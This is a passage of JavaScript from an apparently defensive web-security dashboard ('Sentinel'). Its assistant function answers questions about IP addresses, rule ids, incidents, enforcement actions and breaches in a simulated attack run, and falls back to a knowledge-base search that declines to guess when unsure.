    [/(write|generate|create).*(report|incident report)|report writer/, '#/toolkit/report', 'Report writer'],
  ];
  // Only run a tool when the question is a command ("decode ...", "audit ..."),
  // not a definitional question ("is X safe", "how do I ..."), which wants the KB.
  const wantsTool = /\b(decod|decrypt|crack|audit|analy[sz]|scan|calculat|export|generat|build|identif|run|open|use|pars|investigat)/.test(ql) && !/^\s*(what|why|how|is|are|do|does|can|should|would|explain|define|difference|tell me|list|when)\b/.test(ql);
  for (const [re, link, name] of TOOLROUTE) {
    if (wantsTool && re.test(ql)) return { title: name, text: `Use the ${name} for that. It runs in your browser and nothing you paste is sent anywhere. I'm opening it now.`, live: true, see: [link, 'Open ' + name] };
  }

  if (ipm) {
    const ip = ipm[1];
    const evs = events.filter(e => e.src === ip);
    const acts = actions.filter(a => a.target === ip || (a.target.includes('/') && sameNet(ip, a.target)));
    const enforced = brain.blocked_ip && brain.blocked_ip[ip] ? `blocked until ${fmtTs(brain.blocked_ip[ip])} UTC` : brain.rate_limited && brain.rate_limited[ip] ? `rate-limited until ${fmtTs(brain.rate_limited[ip])} UTC` : 'not under any action right now';
    if (!evs.length && !acts.length) return { title: ip, text: `${ip} has not sent any request in this run and is ${enforced}.`, live: true };
    const c = v => evs.filter(e => e.verdict === v).length;
    const attacks = [...new Set(evs.map(e => e.attack).filter(Boolean))].map(attackName);
    const rules = [...new Set(evs.flatMap(e => e.rules || []))];
    const comp = evs.filter(e => e.compromised);
    let text = `${ip} sent ${evs.length} request${evs.length === 1 ? '' : 's'} in run ${run ? run.id : ''}${attacks.length ? ` as part of: ${attacks.join(', ')}` : ''}. ${c('blocked')} blocked by signatures${rules.length ? ` (rules ${rules.slice(0, 6).join(', ')})` : ''}, ${c('dropped')} dropped and ${c('challenged')} challenged after brain decisions, ${c('allowed')} allowed${comp.length ? `, and ${comp.length} succeeded against the shop (${comp[0].compromised})` : ''}. It is ${enforced}.`;
    if (acts.length) text += '\n\nBrain decisions:\n' + acts.map(a => `• ${fmtTs(a.ts)} ${a.kind} (confidence ${a.confidence}): ${a.reason}${(a.evidence || []).length ? '. Evidence: ' + a.evidence.join('; ') : ''}`).join('\n');
    return { title: `About ${ip}`, text, live: true, see: ['#/hunt', 'Threat hunt'] };
  }
  if (rule && /rule|signature|\bid\b/.test(ql)) {
    const id = Number(rule[1] || rule[2] || rule[3]);
    const r = catalog.find(x => x.id === id);
    const fired = events.filter(e => (e.rules || []).includes(id)).length;
    if (!r) return { title: `Rule ${id}`, text: `There is no rule ${id} in the engine's catalogue.`, live: true };
    return { title: `Rule ${id}`, text: `Rule ${id} (${r.category}, score ${r.score}): ${r.name}. Defined in ${r.source}. It fired on ${fired} request${fired === 1 ? '' : 's'} in this run.${r.pattern ? `\n\nPattern: ${r.pattern}` : ''}`, live: true, see: ['#/detections', 'Detections & Sigma'] };
  }
  if (inc) {
    const id = inc[0].toUpperCase();
    const i = (brain.incidents || []).find(x => x.id === id);
    if (!i) return { title: id, text: `${id} is not in the current run.`, live: true };
    const acts = actions.filter(a => a.incident === id && a.kind !== 'expired');
    return { title: `${id}: ${i.title}`, text: `${i.tier}, ${i.status}, peak confidence ${i.confidence}. Sources: ${i.sources.slice(0, 8).join(', ')}${i.sources.length > 8 ? ` and ${i.sources.length - 8} more` : ''}.\n\n` + acts.map(a => `• ${fmtTs(a.ts)} ${a.kind} ${a.target}: ${a.reason}`).join('\n'), live: true, see: ['#/incidents/' + id, 'Open incident'] };
  }
  if (/(who|what).*(blocked|enforced|rate.?limited|protected)|blocked (ips|addresses)|enforcement/.test(ql)) {
    const list = [...Object.entries(brain.blocked_ip || {}).map(([k, v]) => `• ${k} blocked until ${fmtTs(v)} UTC`), ...Object.entries(brain.blocked_net || {}).map(([k, v]) => `• network ${k} blocked until ${fmtTs(v)} UTC`), ...Object.entries(brain.rate_limited || {}).map(([k, v]) => `• ${k} rate-limited until ${fmtTs(v)} UTC`), ...Object.entries(brain.challenged || {}).map(([k, v]) => `• fingerprint ${k} challenged until ${fmtTs(v)} UTC`), ...Object.entries(brain.protected || {}).map(([k, v]) => `• account ${k} protected until ${fmtTs(v)} UTC`)];
    return { title: 'Active enforcement', text: list.length ? list.join('\n') : 'Nothing is being enforced right now.', live: true, see: ['#/brain', 'Response brain'] };
  }
  if (/(breach|compromis|succeed|(get|got|gets|getting) (through|past|in)|missed|exploited|hacked|bypass)/.test(ql)) {
    const comp = events.filter(e => e.compromised);
    return { title: 'Breaches in this run', text: comp.length ? comp.slice(0, 12).map(e => `• ${fmtTs(e.ts)} ${e.src} ${e.method} ${e.path.slice(0, 70)}: ${e.compromised}`).join('\n') + (comp.length > 12 ? `\n… and ${comp.length - 12} more` : '') : 'No request succeeded against the shop in this run.', live: true };
  }
  if (/false positive/.test(ql) && /(any|were|how many|run)/.test(ql)) {
    const users = events.filter(e => e.role === 'user'), fp = users.filter(e => e.verdict !== 'allowed');
    return { title: 'False positives', text: `${fp.length} of ${users.length} real-shopper requests were stopped in this run.${fp.length ? '\n' + fp.slice(0, 8).map(e => `• ${e.src} ${e.method} ${e.path} → ${e.verdict}`).join('\n') : ''}`, live: true };
  }
  if (/(what happened|summar|status|this run|so far|right now|overview|current run|how did (we|it) do)/.test(ql)) {
    const att = events.filter(e => e.role !== 'user'), users = events.filter(e => e.role === 'user');
    const stopped = att.filter(e => e.verdict !== 'allowed').length, comp = events.filter(e => e.compromised).length;
    const fp = users.filter(e => e.verdict !== 'allowed').length;
    const inc = brain.incidents || [];
    return { title: `Run ${run ? run.id : ''}`, text: `Protection ${run && run.mode === 'monitor' ? 'OFF' : 'ON'}. ${events.length} requests: ${att.length} from attackers, ${users.length} from real shoppers. Sentinel stopped ${stopped} attack requests; ${comp} succeeded against the shop; ${fp} real-shopper requests were blocked. The brain made ${actions.filter(a => a.kind !== 'expired').length} decisions across ${inc.length} incident${inc.length === 1 ? '' : 's'} (${inc.filter(i => i.status === 'open').length} open) and sent ${alerts.length} alerts.`, live: true, see: ['#/report', 'Run report'] };
  }
  return null;
}
function sameNet(ip, cidr) {
  const [n, p] = cidr.split('/'); const bits = Number(p);
  const a = x => x.split('.').reduce((s, o) => (s << 8) + Number(o), 0) >>> 0;
  const m = bits === 0 ? 0 : (0xffffffff << (32 - bits)) >>> 0;
  return ((a(ip) & m) >>> 0) === ((a(n) & m) >>> 0);
}

// One entry point: live answer first, then the knowledge base.
export function ask(question, data) {
  const live = liveAnswer(question, data);
  if (live) return { kind: 'live', ...live, related: search(question, 3).filter(r => r.score > 2).map(r => r.e.q[0]) };
  const hits = search(question, 4);
  if (!hits.length || hits[0].score < 2.2 || hits[0].coverage < 0.5) {
    return { kind: 'none', title: 'Not sure', text: 'I do not have a confident answer to that. I only answer from Sentinel\'s knowledge base and the live run, so I will not guess. Try one of these, or ask about an IP address, a rule number, an incident id, or "what happened in this run".', related: (hits.length ? hits.map(h => h.e.q[0]) : KB.slice(0, 4).map(e => e.q[0])).slice(0, 4) };
  }
  const top = hits[0];
  return { kind: 'kb', title: top.e.q[0], text: top.e.a, cat: top.e.cat, see: top.e.see, confidence: Math.min(0.99, top.score / 12), related: hits.slice(1).filter(h => h.score > 1.5).map(h => h.e.q[0]) };
}
